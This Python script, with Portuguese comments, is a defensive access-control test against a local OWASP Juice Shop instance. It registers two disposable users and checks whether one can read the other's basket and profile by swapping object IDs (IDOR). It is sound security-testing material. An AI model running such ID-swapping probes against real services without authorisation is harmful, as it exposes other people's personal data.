#!/usr/bin/env python3
"""
Verificação Defensiva de Controle de Segurança — WSTG-ATHZ-04 (Testing for Insecure Direct Object References)
Alvo: OWASP Juice Shop (http://localhost:3000)
Objetivo: Com dois usuários de teste descartáveis A e B:
  1. Autenticar como A e tentar acessar o carrinho de compras de B via /rest/basket/:id,
     verificando se a API nega o acesso (401/403) ou expõe os dados de B (IDOR).
  2. Repetir a verificação sistemática de IDOR tentando acessar o perfil de B via outro
     endpoint que referencia objeto por ID (/api/Users/:id) autenticado como A.
"""

import uuid
import requests

BASE_URL = "http://localhost:3000"
TIMEOUT = 10


def register_and_login(tag: str) -> dict:
    uid = uuid.uuid4().hex[:8]
    email = f"wstg_idor_{tag}_{uid}@test.local"
    password = f"Pass!{uid}"
    reg_payload = {
        "email": email,
        "password": password,
        "passwordRepeat": password,
        "securityQuestion": {"id": 1, "question": "Your eldest siblings middle name?"},
        "securityAnswer": "test",
    }
    reg_resp = requests.post(f"{BASE_URL}/api/Users", json=reg_payload, timeout=TIMEOUT)
    reg_resp.raise_for_status()
    user_id = reg_resp.json()["data"]["id"]

    login_resp = requests.post(
        f"{BASE_URL}/rest/user/login",
        json={"email": email, "password": password},
        timeout=TIMEOUT,
    )
    login_resp.raise_for_status()
    auth_data = login_resp.json()["authentication"]
    return {
        "tag": tag,
        "email": email,
        "user_id": user_id,
        "basket_id": auth_data["bid"],
        "token": auth_data["token"],
    }


def add_sample_item_to_basket(user: dict, product_id: int = 1):
    headers = {"Authorization": f"Bearer {user['token']}"}
    payload = {"ProductId": product_id, "BasketId": str(user["basket_id"]), "quantity": 1}
    resp = requests.post(f"{BASE_URL}/api/BasketItems", json=payload, headers=headers, timeout=TIMEOUT)
    return resp.status_code


def run_wstg_view_basket_test():
    print("=" * 78)
    print("TESTE DE VERIFICAÇÃO DEFENSIVA — WSTG-ATHZ-04 (Cobertura Sistemática de IDOR de Leitura)")
    print("=" * 78)

    user_a = register_and_login("UserA")
    user_b = register_and_login("UserB")
    add_sample_item_to_basket(user_b, product_id=1)

    print(f"[Setup] Usuário A criado -> user_id={user_a['user_id']}, basket_id={user_a['basket_id']} ({user_a['email']})")
    print(f"[Setup] Usuário B criado -> user_id={user_b['user_id']}, basket_id={user_b['basket_id']} ({user_b['email']})")

    headers_a = {"Authorization": f"Bearer {user_a['token']}"}

    # Baseline: A acessa seu próprio carrinho
    own_resp = requests.get(f"{BASE_URL}/rest/basket/{user_a['basket_id']}", headers=headers_a, timeout=TIMEOUT)
    print(f"[Baseline] Usuário A acessando o próprio carrinho (/rest/basket/{user_a['basket_id']}) -> HTTP {own_resp.status_code}")

    # Teste 1: A tenta acessar o carrinho de B (/rest/basket/:id)
    print("\n--- Objeto 1: Carrinho de Compras (/rest/basket/:id) ---")
    target_basket_url = f"{BASE_URL}/rest/basket/{user_b['basket_id']}"
    resp_basket = requests.get(target_basket_url, headers=headers_a, timeout=TIMEOUT)
    basket_idor = False

    if resp_basket.status_code == 200:
        data = resp_basket.json().get("data", {})
        products = data.get("Products", [])
        basket_idor = True
        print(f"  Requisição: GET /rest/basket/{user_b['basket_id']} (Autenticado como Usuário A)")
        print(f"  Resposta  : HTTP {resp_basket.status_code} | basket_id retornado={data.get('id')} | UserId dono={data.get('UserId')} | Itens={len(products)}")
        print("  Resultado : FALHA DE CONTROLE (IDOR CONFIRMADO — Carrinho do Usuário B exposto ao Usuário A)")
    elif resp_basket.status_code in (401, 403):
        print(f"  Resposta  : HTTP {resp_basket.status_code} -> OK (Acesso cruzado negado corretamente)")
    else:
        print(f"  Resposta  : HTTP {resp_basket.status_code} -> Comportamento inesperado: {resp_basket.text[:100]}")

    # Teste 2: A tenta acessar os dados de perfil de B (/api/Users/:id)
    print("\n--- Objeto 2: Perfil de Usuário (/api/Users/:id) ---")
    target_user_url = f"{BASE_URL}/api/Users/{user_b['user_id']}"
    resp_user = requests.get(target_user_url, headers=headers_a, timeout=TIMEOUT)
    user_idor = False

    if resp_user.status_code == 200 and user_b["email"] in resp_user.text:
        user_idor = True
        u_data = resp_user.json().get("data", {})
        print(f"  Requisição: GET /api/Users/{user_b['user_id']} (Autenticado como Usuário A)")
        print(f"  Resposta  : HTTP {resp_user.status_code} | id={u_data.get('id')} | email exposto={u_data.get('email')!r} | role={u_data.get('role')!r}")
        print("  Resultado : FALHA DE CONTROLE (IDOR CONFIRMADO — Perfil do Usuário B exposto ao Usuário A)")
    elif resp_user.status_code in (401, 403):
        print(f"  Resposta  : HTTP {resp_user.status_code} -> OK (Acesso ao perfil de outro usuário negado)")
    else:
        print(f"  Resposta  : HTTP {resp_user.status_code} -> Resposta: {resp_user.text[:100]}")

    print("\n" + "=" * 78)
    print("RELATÓRIO DE COBERTURA SISTEMÁTICA DE IDOR (WSTG-ATHZ-04)")
    print("=" * 78)
    print(f"1. GET /rest/basket/:id (Carrinho de B acessado por A) : {'VULNERÁVEL (HTTP 200)' if basket_idor else 'SEGURO'}")
    print(f"2. GET /api/Users/:id   (Perfil de B acessado por A)   : {'VULNERÁVEL (HTTP 200)' if user_idor else 'SEGURO'}")
    print("=" * 78)


if __name__ == "__main__":
    run_wstg_view_basket_test()
